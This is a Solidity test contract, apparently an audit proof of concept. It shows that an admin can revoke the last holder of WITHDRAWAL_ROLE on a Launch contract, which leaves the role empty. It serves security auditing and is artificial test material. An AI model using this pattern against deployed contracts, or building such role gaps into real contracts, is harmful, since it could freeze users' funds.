// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_530_L02_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        _setupLaunchGroup();

        address adminAddr = admin.addr;
        _attacker(adminAddr);

        bytes32 withdrawalRole = launch.WITHDRAWAL_ROLE();
        assertTrue(launch.hasRole(withdrawalRole, testWithdrawalAddress), "withdrawal address should have role");
        assertEq(launch.getRoleMemberCount(withdrawalRole), 1, "should be last member");

        vm.prank(adminAddr);
        bool ok = _bypass(
            "admin revoke last WITHDRAWAL_ROLE member",
            address(launch),
            abi.encodeCall(launch.revokeRole, (withdrawalRole, testWithdrawalAddress))
        );

        assertTrue(ok, "admin could not revoke last withdrawal member");
        assertEq(launch.getRoleMemberCount(withdrawalRole), 0, "role should be empty");
    }
}
